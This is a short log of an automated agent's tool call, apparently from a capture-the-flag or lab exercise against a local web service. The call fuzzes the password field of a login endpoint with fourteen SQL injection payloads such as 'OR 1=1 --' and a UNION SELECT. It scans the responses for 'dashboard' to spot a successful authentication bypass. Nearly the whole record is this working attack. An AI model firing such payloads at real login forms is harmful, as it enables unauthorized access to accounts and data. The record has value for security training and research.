# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"form":{"password":"{{params(p)}}","user_id":"10019","username":"flag"},"fuzztag":true,"identifier":"sqli_password_flag","max-body-size":400,"max-requests":14,"method":"POST","redirect-times":0,"regexp-match":"Incorrect|dashboard","timeout":10,"url":"http://127.0.0.1:32825/password/flag","variables":{"p":["' OR '1'='1","flag' --","' OR 1=1 --","' OR TRUE --","flag'/**/","'='","' OR 'a'='a","flag'-- -","\\' OR 1=1 --","' UNION SELECT 'test","test' --","flag' #","' #","' OR 1=1 #"]}}}
```

